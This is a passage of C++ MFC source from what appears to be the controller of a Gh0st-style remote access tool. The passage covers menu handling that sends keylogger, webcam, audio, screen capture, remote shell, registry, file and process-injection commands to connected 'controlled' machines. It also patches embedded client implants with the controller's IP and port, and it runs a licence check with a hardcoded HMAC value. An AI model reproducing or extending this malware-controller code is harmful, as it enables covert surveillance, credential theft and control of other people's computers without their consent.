    Menu.SetMenuItemBitmaps(ID_ONLINE_INJ_NOTEPAD, MF_BYCOMMAND, &m_bmOnline[18], &m_bmOnline[18]);
    Menu.SetMenuItemBitmaps(ID_PROXY_PORT, MF_BYCOMMAND, &m_bmOnline[19], &m_bmOnline[19]);
    // Session management icons (shutdown/reboot/logout)
    Menu.SetMenuItemBitmaps(ID_MACHINE_SHUTDOWN, MF_BYCOMMAND, &m_bmOnline[21], &m_bmOnline[21]);
    Menu.SetMenuItemBitmaps(ID_MACHINE_REBOOT, MF_BYCOMMAND, &m_bmOnline[22], &m_bmOnline[22]);
    Menu.SetMenuItemBitmaps(ID_MACHINE_LOGOUT, MF_BYCOMMAND, &m_bmOnline[23], &m_bmOnline[23]);
    Menu.SetMenuItemBitmaps(ID_PROXY_PORT_STD, MF_BYCOMMAND, &m_bmOnline[24], &m_bmOnline[24]);
    Menu.SetMenuItemBitmaps(ID_CANCEL_SHARE, MF_BYCOMMAND, &m_bmOnline[50], &m_bmOnline[50]);

    Menu.ModifyMenuL(ID_ONLINE_AUTHORIZE, MF_BYCOMMAND | MF_STRING, ID_ONLINE_AUTHORIZE, _T("发送授权"));

    // ============================================================
    //  UIBranding: 根据编译时配置或运行时功能标志隐藏右键菜单项
    // ============================================================
    if (SHOULD_HIDE_CTX(HIDE_CTX_MESSAGE, CF_MESSAGE))
        SubMenu->DeleteMenu(ID_ONLINE_MESSAGE, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_UPDATE, CF_UPDATE))
        SubMenu->DeleteMenu(ID_ONLINE_UPDATE, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_DELETE, CF_DELETE))
        SubMenu->DeleteMenu(ID_ONLINE_DELETE, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_SHARE, CF_SHARE))
        SubMenu->DeleteMenu(ID_ONLINE_SHARE, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_PROXY, CF_PROXY))
        SubMenu->DeleteMenu(ID_MAIN_PROXY, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_HOSTNOTE, CF_HOSTNOTE))
        SubMenu->DeleteMenu(ID_ONLINE_HOSTNOTE, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_VIRTUAL_DESKTOP, CF_VIRTUAL_DESKTOP))
        SubMenu->DeleteMenu(ID_ONLINE_VIRTUAL_DESKTOP, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_GRAY_DESKTOP, CF_GRAY_DESKTOP))
        SubMenu->DeleteMenu(ID_ONLINE_GRAY_DESKTOP, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_REMOTE_DESKTOP, CF_REMOTE_DESKTOP))
        SubMenu->DeleteMenu(ID_ONLINE_REMOTE_DESKTOP, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_H264_DESKTOP, CF_H264_DESKTOP))
        SubMenu->DeleteMenu(ID_ONLINE_H264_DESKTOP, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_AUTHORIZE, CF_AUTHORIZE))
        SubMenu->DeleteMenu(ID_ONLINE_AUTHORIZE, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_UNAUTHORIZE, CF_UNAUTHORIZE))
        SubMenu->DeleteMenu(ID_ONLINE_UNAUTHORIZE, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_ASSIGN_TO, CF_ASSIGN_TO))
        SubMenu->DeleteMenu(ID_ONLINE_ASSIGN_TO, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_ADD_WATCH, CF_ADD_WATCH))
        SubMenu->DeleteMenu(ID_ONLINE_ADD_WATCH, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_LOGIN_NOTIFY, CF_LOGIN_NOTIFY))
        SubMenu->DeleteMenu(ID_ONLINE_LOGIN_NOTIFY, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_RUN_AS_ADMIN, CF_RUN_AS_ADMIN))
        SubMenu->DeleteMenu(ID_ONLINE_RUN_AS_ADMIN, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_UNINSTALL, CF_UNINSTALL))
        SubMenu->DeleteMenu(ID_ONLINE_UNINSTALL, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_PRIVATE_SCREEN, CF_PRIVATE_SCREEN))
        SubMenu->DeleteMenu(ID_ONLINE_PRIVATE_SCREEN, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_REGROUP, CF_REGROUP))
        SubMenu->DeleteMenu(ID_ONLINE_REGROUP, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_INJ_NOTEPAD, CF_INJ_NOTEPAD))
        SubMenu->DeleteMenu(ID_ONLINE_INJ_NOTEPAD, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_PROXY_PORT, CF_PROXY_PORT))
        SubMenu->DeleteMenu(ID_PROXY_PORT, MF_BYCOMMAND);
    if (SHOULD_HIDE_CTX(HIDE_CTX_PROXY_PORT_STD, CF_PROXY_PORT_STD))
        SubMenu->DeleteMenu(ID_PROXY_PORT_STD, MF_BYCOMMAND);

    // --- 机器管理子菜单 ---
    CMenu* pMachineMenu = FindSubMenuByCommand(SubMenu, ID_MACHINE_SHUTDOWN);
    if (pMachineMenu) {
        if (SHOULD_HIDE_CTX(HIDE_CTX_MACHINE_SHUTDOWN, CF_MACHINE_SHUTDOWN))
            pMachineMenu->DeleteMenu(ID_MACHINE_SHUTDOWN, MF_BYCOMMAND);
        if (SHOULD_HIDE_CTX(HIDE_CTX_MACHINE_REBOOT, CF_MACHINE_REBOOT))
            pMachineMenu->DeleteMenu(ID_MACHINE_REBOOT, MF_BYCOMMAND);
        if (SHOULD_HIDE_CTX(HIDE_CTX_MACHINE_LOGOUT, CF_MACHINE_LOGOUT))
            pMachineMenu->DeleteMenu(ID_MACHINE_LOGOUT, MF_BYCOMMAND);
        if (pMachineMenu->GetMenuItemCount() == 0) {
            for (UINT i = 0; i < SubMenu->GetMenuItemCount(); i++) {
                if (SubMenu->GetSubMenu(i) == pMachineMenu) {
                    SubMenu->DeleteMenu(i, MF_BYPOSITION);
                    break;
                }
            }
        }
    }

    // --- 执行命令子菜单 ---
    CMenu* pExecMenu = FindSubMenuByCommand(SubMenu, ID_EXECUTE_DOWNLOAD);
    if (pExecMenu) {
        if (SHOULD_HIDE_CTX(HIDE_CTX_EXECUTE_DOWNLOAD, CF_EXECUTE_DOWNLOAD))
            pExecMenu->DeleteMenu(ID_EXECUTE_DOWNLOAD, MF_BYCOMMAND);
        if (SHOULD_HIDE_CTX(HIDE_CTX_EXECUTE_UPLOAD, CF_EXECUTE_UPLOAD))
            pExecMenu->DeleteMenu(ID_EXECUTE_UPLOAD, MF_BYCOMMAND);
        if (SHOULD_HIDE_CTX(HIDE_CTX_EXECUTE_TESTRUN, CF_EXECUTE_TESTRUN))
            pExecMenu->DeleteMenu(ID_EXECUTE_TESTRUN, MF_BYCOMMAND);
        if (SHOULD_HIDE_CTX(HIDE_CTX_EXECUTE_GHOST, CF_EXECUTE_GHOST))
            pExecMenu->DeleteMenu(ID_EXECUTE_GHOST, MF_BYCOMMAND);
        if (pExecMenu->GetMenuItemCount() == 0) {
            for (UINT i = 0; i < SubMenu->GetMenuItemCount(); i++) {
                if (SubMenu->GetSubMenu(i) == pExecMenu) {
                    SubMenu->DeleteMenu(i, MF_BYPOSITION);
                    break;
                }
            }
        }
    }

    // 创建一个新的子菜单
    CMenu newMenu;
    if (!newMenu.CreatePopupMenu()) {
        MessageBoxL(_T("创建执行代码的子菜单失败!"), "提示", MB_ICONINFORMATION);
        return;
    }

    int i = 0;
    for (const auto& s : m_DllList) {
        // 向子菜单中添加菜单项
        newMenu.AppendMenuL(MF_STRING, ID_DYNAMIC_MENU_BASE + i++, s->Name.c_str());
    }
    if (i == 0) {
        newMenu.AppendMenuL(MF_STRING, ID_DYNAMIC_MENU_BASE, "操作指导");
    }
    // 将子菜单添加到主菜单中
    SubMenu->AppendMenuL(MF_STRING | MF_POPUP, (UINT_PTR)newMenu.Detach(), _T("执行代码"));

    int	iCount = SubMenu->GetMenuItemCount();
    EnterCriticalSection(&m_cs);
    int n = m_CList_Online.GetSelectedCount();
    LeaveCriticalSection(&m_cs);
    if (n == 0) {       //如果没有选中
        for (int i = 0; i < iCount; ++i) {
            SubMenu->EnableMenuItem(i, MF_BYPOSITION | MF_DISABLED | MF_GRAYED);          //菜单全部变灰
        }
    }

    // 刷新菜单显示
    DrawMenuBar();
    SubMenu->TrackPopupMenu(TPM_LEFTALIGN, Point.x, Point.y, this);

    *pResult = 0;
}


void CMy2015RemoteDlg::OnOnlineMessage()
{
    BYTE bToken = COMMAND_TALK;   //向被控端发送一个COMMAND_SYSTEM
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

// 从资源中读取被控端文件，并根据用户选择修改连接信息后返回给发送线程
BYTE* ReadExeFromResource(DWORD& outSize, int resourceId, int iType, int iStartup, 
    const std::string& dir, const std::string& name, int cmd, int sizeofSize)
{
    DWORD dwFileSize = 0;
    BYTE* szBuffer = ReadResource(resourceId, dwFileSize);
    outSize = dwFileSize;
    CONNECT_ADDRESS g_ConnectAddress = { FLAG_FINDEN };
	char* pSearchStart = (char*)szBuffer;
    int iOffset = MemoryFind(pSearchStart, (char*)g_ConnectAddress.Flag(), dwFileSize, g_ConnectAddress.FlagLen());
    if (iOffset == -1) {
        SAFE_DELETE(szBuffer);
        return NULL;
    }
    // 获取有效地址（优先使用上级FRP配置）
    std::string effectiveIP;
    int effectivePort;
    CMy2015RemoteDlg::GetEffectiveMasterAddress(effectiveIP, effectivePort);
    if (effectiveIP.empty()) effectiveIP = "127.0.0.1";
    std::string effectivePortStr = std::to_string(effectivePort);

    while (iOffset != -1 && dwFileSize >= sizeof(CONNECT_ADDRESS)) {
        CONNECT_ADDRESS* dst = (CONNECT_ADDRESS*)(pSearchStart + iOffset);
        dst->SetAdminId(GetMasterHash().c_str());
        memcpy(dst->szFlag, GetMasterId().c_str(), 16);
        strcpy_s(dst->szServerIP, effectiveIP.c_str());
        strcpy_s(dst->szPort, effectivePortStr.c_str());
        dst->Encrypt();
        dst->iType = iType;
        dst->iStartup = iStartup;
        strcpy_s(dst->szBuildDate, DLL_VERSION);
        memcpy(dst->pwdHash, GetPwdHash().c_str(), 64);
        strcpy_s(dst->installDir, dir.c_str());
        strcpy_s(dst->installName, name.c_str());
        pSearchStart += iOffset + sizeof(CONNECT_ADDRESS);
		dwFileSize -= iOffset + sizeof(CONNECT_ADDRESS);
        iOffset = MemoryFind(pSearchStart, (char*)g_ConnectAddress.Flag(), dwFileSize, g_ConnectAddress.FlagLen());
    }
    BYTE *buffer = new BYTE[outSize + 1 + sizeofSize];
    buffer[0] = cmd;
    memcpy(buffer + 1, &outSize, sizeofSize);
    memcpy(buffer + 1 + sizeofSize, szBuffer, outSize);
    SAFE_DELETE_ARRAY(szBuffer);
	return buffer;
}

void CMy2015RemoteDlg::OnOnlineUpdate()
{
    context* ContextObject = nullptr;
    EnterCriticalSection(&m_cs);
    int n = m_CList_Online.GetSelectedCount();
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    if (Pos) {
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        ContextObject = GetContextByListIndex(iItem);
    }
    LeaveCriticalSection(&m_cs);
    if (n != 1 || !ContextObject) {
        MessageBoxL(_T("请选择一个被控程序进行升级!"), _T("提示"), MB_ICONWARNING);
        return;
    }
    if (IDYES != MessageBoxL(_T("确定升级选定的被控程序吗?\n需受控程序支持方可生效!"),
                             _T("提示"), MB_ICONQUESTION | MB_YESNO))
        return;
    PBYTE buffer = nullptr;
    ULONGLONG fileSize = 0;
    CString clientType = ContextObject->GetAdditionalData(RES_CLIENT_TYPE).GetString();
    if (clientType == "EXE") {
        CUpdateDlg dlg(this);
        if (dlg.DoModal() != IDOK)
            return;
        DWORD dwFileSize = 0;
        BOOL is64bit = "64" == ContextObject->GetAdditionalData(RES_PROGRAM_BITS);
        std::filesystem::path path = ContextObject->GetAdditionalData(RES_FILE_PATH).GetString();
        std::string stem = path.stem().string();
        std::string dirName = path.parent_path().filename().string();
        buffer = ReadExeFromResource(dwFileSize, dlg.m_nSelected ? (is64bit ? IDR_GHOST_X64 : IDR_GHOST_X86) :
            (is64bit ? IDR_TESTRUN_X64 : IDR_TESTRUN_X86), dlg.m_nSelected ? CLIENT_TYPE_ONE : CLIENT_TYPE_MEMDLL,
            dlg.m_nSelected ? Startup_GhostMsc : Startup_TestRunMsc, dirName, stem, COMMAND_UPDATE, 8);
		fileSize = dwFileSize;
    } else if (clientType == "DLL") {
        Buffer* buf = m_ServerDLL[PAYLOAD_DLL_X64];
        fileSize = buf->length(true) - 6;
        buffer = new BYTE[fileSize + 9];
        buffer[0] = COMMAND_UPDATE;
        memcpy(buffer + 1, &fileSize, 8);
        memcpy(buffer + 9, buf->c_str() + 6, fileSize);
    } else if (clientType == "SC" || clientType == "MDLL") {
        fileSize = 0;
        buffer = new BYTE[fileSize + 9]();
        buffer[0] = COMMAND_UPDATE;
    }

    if (buffer) {
        SendSelectedCommand((PBYTE)buffer, 9 + fileSize);
        delete[] buffer;
    }
}

std::string floatToString(float f)
{
    char buf[32];
    snprintf(buf, sizeof(buf), "%.2f", f);
    return std::string(buf);
}

void CMy2015RemoteDlg::OnOnlineDelete()
{
    // TODO: 在此添加命令处理程序代码
    if (IDYES != MessageBoxL(_T("确定删除选定的被控计算机吗?"), _T("提示"), MB_ICONQUESTION | MB_YESNO))
        return;

    BYTE bToken = COMMAND_BYE;   //向被控端发送一个COMMAND_SYSTEM
    SendSelectedCommand(&bToken, sizeof(BYTE));   //Context     PreSending   PostSending

    EnterCriticalSection(&m_cs);
    // 收集选中的索引（从大到小排序，避免删除时索引变化问题）
    std::vector<int> selectedItems;
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while (Pos) {
        selectedItems.push_back(m_CList_Online.GetNextSelectedItem(Pos));
    }
    std::sort(selectedItems.rbegin(), selectedItems.rend());

    for (int iItem : selectedItems) {
        context* ctx = GetContextByListIndex(iItem);
        if (!ctx) continue;

        CString strIP = ctx->GetClientData(ONLINELIST_IP);
        auto tm = ctx->GetAliveTime();
        std::string aliveInfo = tm >= 86400 ? floatToString(tm / 86400.f) + " d" :
                                tm >= 3600 ? floatToString(tm / 3600.f) + " h" :
                                tm >= 60 ? floatToString(tm / 60.f) + " m" : floatToString(tm) + " s";
        RemoveFromHostList(ctx);
        ctx->Destroy();
        strIP += _L(_T("断开连接"));
        ShowMessage(_TR("操作成功"), strIP + "[" + aliveInfo.c_str() + "]");
        Mprintf("%s 断开链接 [%s]\n", strIP, aliveInfo.c_str());
    }

    // 虚拟列表：重建过滤索引并更新项目计数
    RebuildFilteredIndices();
    m_CList_Online.SetItemCountExV((int)m_FilteredIndices.size(), LVSICF_NOINVALIDATEALL | LVSICF_NOSCROLL);
    {
        CListCtrlEx::ScopedEraseBkgnd scope(m_CList_Online);
        m_CList_Online.RedrawWindow(NULL, NULL, RDW_ERASE | RDW_INVALIDATE | RDW_UPDATENOW);
    }
    LeaveCriticalSection(&m_cs);
}

VOID CMy2015RemoteDlg::OnOnlineCmdManager()
{
    BYTE	bToken = COMMAND_SHELL;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}


VOID CMy2015RemoteDlg::OnOnlineProcessManager()
{
    BYTE	bToken = COMMAND_SYSTEM;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

VOID CMy2015RemoteDlg::OnOnlineWindowManager()
{
    BYTE	bToken = COMMAND_WSLIST;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

// 是否继续远程控制：如果选择多个，则继续；如果选择单个且用户锁屏无SYSTEM权限，则提示
BOOL CMy2015RemoteDlg::ShouldRemoteControl()
{
    context* ContextObject = nullptr;
    EnterCriticalSection(&m_cs);
    int count = m_CList_Online.GetSelectedCount();
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    CString activeWnd, userName;
    if (Pos) {
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        ContextObject = GetContextByListIndex(iItem);
        if (ContextObject) {
            activeWnd = ContextObject->GetClientData(ONLINELIST_LOGINTIME);
            userName = ContextObject->GetAdditionalData(RES_USERNAME);
        }
    }
    LeaveCriticalSection(&m_cs);
    if (count == 1 && userName != "SYSTEM" && activeWnd.Find("Locked") == 0) {
        if (IDYES != MessageBoxL("计算机已经被用户锁屏，程序无 SYSTEM 权限。\r\n可能无法进行远程桌面控制，是否继续?", "提示", MB_YESNO))
            return FALSE;
    }
    return TRUE;
}

void screenParamModifier(context* ctx, void* user)
{
    auto version = ctx->GetClientData(ONLINELIST_VERSION);
    if (!IsDateGreaterOrEqual(version, "Feb 8 2026")) {
        char* param = (char*)user;
        int algo = param[2];
        if (algo == ALGORITHM_RGB565) {
            param[2] = ALGORITHM_DIFF;
        }
    }
}

VOID CMy2015RemoteDlg::OnOnlineDesktopManager()
{
    if (!ShouldRemoteControl())
        return;
    int n = THIS_CFG.GetInt("settings", "DXGI");
    BOOL all = THIS_CFG.GetInt("settings", "MultiScreen", TRUE);
    CString algo = THIS_CFG.GetStr("settings", "ScreenCompress", "").c_str();
    BYTE	bToken[32] = { COMMAND_SCREEN_SPY, n, algo.IsEmpty() ? ALGORITHM_RGB565 : atoi(algo.GetString()), all};
    SendSelectedCommand(bToken, sizeof(bToken), screenParamModifier, bToken);
}

VOID CMy2015RemoteDlg::OnOnlineFileManager()
{
    BYTE	bToken = COMMAND_LIST_DRIVE;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

VOID CMy2015RemoteDlg::OnOnlineAudioManager()
{
    BYTE	bToken = COMMAND_AUDIO;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

VOID CMy2015RemoteDlg::OnOnlineVideoManager()
{
    BYTE	bToken = COMMAND_WEBCAM;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

VOID CMy2015RemoteDlg::OnOnlineServerManager()
{
    BYTE	bToken = COMMAND_SERVICES;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

VOID CMy2015RemoteDlg::OnOnlineRegisterManager()
{
    BYTE	bToken = COMMAND_REGEDIT;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

VOID CMy2015RemoteDlg::OnOnlineKeyboardManager()
{
    BYTE	bToken = COMMAND_KEYBOARD;
    SendSelectedCommand(&bToken, sizeof(BYTE));
}

std::vector<std::string> splitString(const std::string& str, char delimiter)
{
    std::vector<std::string> result;
    std::stringstream ss(str);
    std::string item;

    while (std::getline(ss, item, delimiter)) {
        result.push_back(item);
    }
    return result;
}

std::string joinString(const std::vector<std::string>& tokens, char delimiter)
{
    std::ostringstream oss;

    for (size_t i = 0; i < tokens.size(); ++i) {
        oss << tokens[i];
        if (i != tokens.size() - 1) {  // 在最后一个元素后不添加分隔符
            oss << delimiter;
        }
    }

    return oss.str();
}


bool CMy2015RemoteDlg::CheckValid(int trail)
{
    static DateVerify verify;
    BOOL isTrail = trail < 0 ? FALSE : verify.isTrail(trail);

    if (!isTrail) {
        const Validation *verify = GetValidation();
        std::string masterHash = GetMasterHash();
        if (masterHash != GetPwdHash() && !verify->IsValid()) {
            return false;
        }

        auto settings = "settings", pwdKey = "Password";
        // 验证口令
        CPasswordDlg dlg(this);
        std::string hardwareID = GetHardwareID();
        std::string hashedID = hashSHA256(hardwareID);
        std::string deviceID = getFixedLengthID(hashedID);
        CString pwd = THIS_CFG.GetStr(settings, pwdKey, "").c_str();

        dlg.m_sDeviceID = deviceID.c_str();
        dlg.m_sPassword = pwd;
        if (pwd.IsEmpty() && IDOK != dlg.DoModal() || dlg.m_sPassword.IsEmpty()) {
            return false;
        }
        deviceID = dlg.m_sDeviceID.GetBuffer();

        // 密码形式：20250209 - 20350209: SHA256: HostNum
        auto v = splitString(dlg.m_sPassword.GetBuffer(), '-');
        if (v.size() != 6 && v.size() != 7) {
            THIS_CFG.SetStr(settings, pwdKey, "");
            THIS_APP->MessageBox(_TR("格式错误，请重新申请口令!"), _TR("提示"), MB_ICONINFORMATION);
            return false;
        }

        // 检查是否为 V2 授权
        std::string pwdHmac = THIS_CFG.GetStr(settings, "PwdHmac", "");
        bool isV2 = pwdHmac.length() > 3 && pwdHmac.substr(0, 3) == "v2:";

        if (isV2) {
            // V2 授权验证：使用 ECDSA 签名
            std::string passcode = dlg.m_sPassword.GetString();
            if (!verifyPasswordV2(deviceID, passcode, pwdHmac, g_LicensePublicKey)) {
                THIS_CFG.SetStr(settings, pwdKey, "");
                THIS_CFG.SetStr(settings, "PwdHmac", "");
                if (pwd.IsEmpty() || IDOK != dlg.DoModal()) {
                    if (!dlg.m_sPassword.IsEmpty())
                        THIS_APP->MessageBox(_TR("口令错误, 无法继续操作!") + "\r\n[V2]" + _TR("请通过工具菜单重新输入口令。"), _TR("提示"), MB_ICONWARNING);
                    return false;
                }
            }
        } else {
            // V1 授权验证：使用密钥派生比对
            std::vector<std::string> subvector(v.end() - 4, v.end());
            std::string password = v[0] + " - " + v[1] + ": " + GetUpperHash() + (v.size()==6?"":": "+v[2]);
            std::string finalKey = deriveKey(password, deviceID);
            std::string hash256 = joinString(subvector, '-');
            std::string fixedKey = getFixedLengthID(finalKey);
            if (hash256 != fixedKey) {
                THIS_CFG.SetStr(settings, pwdKey, "");
                THIS_CFG.SetStr(settings, "PwdHmac", "");
                if (pwd.IsEmpty() || hash256 != fixedKey || IDOK != dlg.DoModal()) {
                    if (!dlg.m_sPassword.IsEmpty())
                        THIS_APP->MessageBox(_TR("口令错误, 无法继续操作!") + "\r\n[V1]" + _TR("请通过工具菜单重新输入口令。"), _TR("提示"), MB_ICONWARNING);
                    return false;
                }
            }
        }
        // 判断是否过期
        // 注意：过期时不清理 Password 和 PwdHmac，以便仍能发起授权请求获取延期
        auto pekingTime = ToPekingTime(nullptr);
        char curDate[9];
        std::strftime(curDate, sizeof(curDate), "%Y%m%d", &pekingTime);
        if (curDate < v[0] || curDate > v[1]) {
            THIS_APP->MessageBox(_TR("口令过期，请重新申请口令!"), _TR("提示"), MB_ICONINFORMATION);
            return false;
        }
        if (dlg.m_sPassword != pwd)
            THIS_CFG.SetStr(settings, pwdKey, dlg.m_sPassword.GetString());
        if (GetPwdHash() == masterHash && GetHMAC().length() != 16) {
            SetHMAC("1fafa2a373ae5bb0");
        }
        int maxConn = v.size() == 7 ? atoi(v[2].c_str()) : 2;
        if (maxConn != m_nMaxConnection) {
            m_nMaxConnection = maxConn;
            THIS_APP->UpdateMaxConnection(m_nMaxConnection);
        }
    }
#ifdef _DEBUG
    SetTimer(TIMER_CHECK, 10 * 1000, NULL);
#else
    SetTimer(TIMER_CHECK, 600 * 1000, NULL);
#endif
    return true;
}

void CMy2015RemoteDlg::OnOnlineBuildClient()
{
    // TODO: 在此添加命令处理程序代码
    CBuildDlg Dlg;
    Dlg.m_strIP = THIS_CFG.GetStr("settings", "master", "").c_str();
    int Port = THIS_CFG.Get1Int("settings", "ghost", ';', 6543);
    Dlg.m_strIP = Dlg.m_strIP.IsEmpty() ? "127.0.0.1" : Dlg.m_strIP;
    Dlg.m_strPort = Port <= 0 ? "6543" : std::to_string(Port).c_str();
    Dlg.DoModal();
}

VOID CMy2015RemoteDlg::SendSelectedCommand(PBYTE  szBuffer, ULONG ulLength, contextModifier cb, void* user)
{
    EnterCriticalSection(&m_cs);
    POSITION Pos = m_CList_Online.GetFirstSelectedItemPosition();
    while(Pos) {
        int	iItem = m_CList_Online.GetNextSelectedItem(Pos);
        context* ContextObject = GetContextByListIndex(iItem);
        if (!ContextObject) continue;
        if (!ContextObject->IsLogin() && szBuffer[0] != COMMAND_BYE)
            continue;
        if (szBuffer[0] == COMMAND_UPDATE) {
            CString data = ContextObject->GetClientData(ONLINELIST_CLIENTTYPE);
            if (data == "SC" || data == "MDLL") {
                ContextObject->Send2Client(szBuffer, 1);
                continue;
            }
        }
        if (cb) cb(ContextObject, user);
        ContextObject->Send2Client(szBuffer, ulLength);
    }
    LeaveCriticalSection(&m_cs);
}

VOID CMy2015RemoteDlg::SendAllCommand(PBYTE  szBuffer, ULONG ulLength)
{
    EnterCriticalSection(&m_cs);
    for (context* ContextObject : m_HostList) {
        if (!ContextObject) continue;
        if (!ContextObject->IsLogin() && szBuffer[0] != COMMAND_BYE)
            continue;
        if (szBuffer[0] == COMMAND_UPDATE) {
            CString data = ContextObject->GetClientData(ONLINELIST_CLIENTTYPE);
            if (data == "SC" || data == "MDLL") {
                ContextObject->Send2Client(szBuffer, 1);
                continue;
            }
        }
        ContextObject->Send2Client(szBuffer, ulLength);
    }
    LeaveCriticalSection(&m_cs);
}

//真彩Bar
VOID CMy2015RemoteDlg::OnAbout()
{
    MessageBoxL("Copyleft (c) FTU 2019-2026" + CString(" v") + VERSION_STR + _L("\n编译日期: ") + __DATE__ +
                CString(sizeof(void*)==8 ? " (x64)" : " (x86)"), "关于", MB_ICONINFORMATION);
}

// 工具栏搜索按钮
void CMy2015RemoteDlg::OnToolbarSearch()
{
    if (!m_pSearchBar) {
        m_pSearchBar = new CSearchBarDlg(this);
    }
    if (m_pSearchBar->GetSafeHwnd() && m_pSearchBar->IsWindowVisible()) {
        m_pSearchBar->Hide();
    } else {
        m_pSearchBar->Show();
    }
}

//托盘Menu
void CMy2015RemoteDlg::OnNotifyShow()
{
    BOOL v=	IsWindowVisible();
    ShowWindow(v? SW_HIDE : SW_SHOW);
}


void CMy2015RemoteDlg::OnNotifyExit()
{
    Release();
    __super::OnOK(); // 关闭对话框
}


//固态菜单
void CMy2015RemoteDlg::OnMainSet()
{
    CSettingDlg  Dlg(this);
    Dlg.m_nMax_Connect = m_nMaxConnection;
    BOOL use = THIS_CFG.GetInt("frp", "UseFrp");
    int port = THIS_CFG.GetInt("frp", "server_port", 7000);
    auto token = THIS_CFG.GetStr("frp", "token");
	auto master = THIS_CFG.GetStr("settings", "master");
    auto ret = Dlg.DoModal();   //模态 阻塞
    if (ret != IDOK) return;

    BOOL use_new = THIS_CFG.GetInt("frp", "UseFrp");
    int port_new = THIS_CFG.GetInt("frp", "server_port", 7000);
    auto token_new = THIS_CFG.GetStr("frp", "token");
    auto master_new = THIS_CFG.GetStr("settings", "master");
    ApplyFrpSettings();
    if (use_new != use) {
        MessageBoxL("修改FRP代理开关，需要重启当前应用程序方可生效。", "提示", MB_ICONINFORMATION);
    } else if (port != port_new || token != token_new || master_new != master) {
        // 重启所有 FRP 连接
        for (size_t i = 0; i < m_frpInstances.size(); ++i) {
            m_frpInstances[i].status = STATUS_STOP;
        }
        Sleep(200);
        for (size_t i = 0; i < m_frpInstances.size(); ++i) {
            m_frpInstances[i].status = STATUS_RUN;
        }
    }
    if (use && use_new && m_frpInstances.empty()) {
#ifdef _WIN64
        MessageBoxL("FRP代理服务异常，需要重启当前应用程序进行重试。", "提示", MB_ICONINFORMATION);
#endif
    }
    int m = atoi(THIS_CFG.GetStr("settings", "ReportInterval", "5").c_str());
    int n = THIS_CFG.GetInt("settings", "SoftwareDetect");
    if (m== m_settings.ReportInterval && n == m_settings.DetectSoftware) {
        return;
    }

    LVCOLUMN lvColumn;
    memset(&lvColumn, 0, sizeof(LVCOLUMN));
    lvColumn.mask = LVCF_TEXT;
    lvColumn.pszText = Dlg.m_sSoftwareDetect.GetBuffer();
    CLock L(m_cs);
    m_settings.ReportInterval = m;
    m_settings.DetectSoftware = n;
    m_CList_Online.SetColumn(ONLINELIST_VIDEO, &lvColumn);
    SendMasterSettings(nullptr, m_settings);
}


void CMy2015RemoteDlg::OnMainExit()
{
    Release();
    __super::OnOK(); // 关闭对话框
}

std::string exec(const std::string& cmd)
{
    HANDLE hReadPipe, hWritePipe;
    SECURITY_ATTRIBUTES sa = { sizeof(SECURITY_ATTRIBUTES), NULL, TRUE };

    if (!CreatePipe(&hReadPipe, &hWritePipe, &sa, 0)) {
        return "";
    }

    STARTUPINFOA si = {};
    PROCESS_INFORMATION pi = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdOutput = hWritePipe;
    si.hStdError = hWritePipe;
    si.wShowWindow = SW_HIDE;

    std::string command = "cmd.exe /C " + cmd;

    if (!CreateProcessA(
            NULL,
            (char*)command.data(),
            NULL,
            NULL,
            TRUE,
            CREATE_NO_WINDOW,
            NULL,
            NULL,
            &si,
            &pi
        )) {
        SAFE_CLOSE_HANDLE(hReadPipe);
        SAFE_CLOSE_HANDLE(hWritePipe);
        return "";
    }

    SAFE_CLOSE_HANDLE(hWritePipe);

    char buffer[256];
    std::string result;
    DWORD bytesRead;

    while (ReadFile(hReadPipe, buffer, sizeof(buffer) - 1, &bytesRead, NULL) && bytesRead > 0) {
        buffer[bytesRead] = '\0';
        result += buffer;
    }

    SAFE_CLOSE_HANDLE(hReadPipe);
    WaitForSingleObject(pi.hProcess, INFINITE);
    SAFE_CLOSE_HANDLE(pi.hProcess);
    SAFE_CLOSE_HANDLE(pi.hThread);

    return result;
}

std::vector<std::string> splitByNewline(const std::string& input)
{
    std::vector<std::string> lines;
    std::istringstream stream(input);
    std::string line;

    while (std::getline(stream, line)) {
        lines.push_back(line);
    }

    return lines;
}

BOOL CMy2015RemoteDlg::Activate(const std::string& nPort,int nMaxConnection, const std::string& method)
{
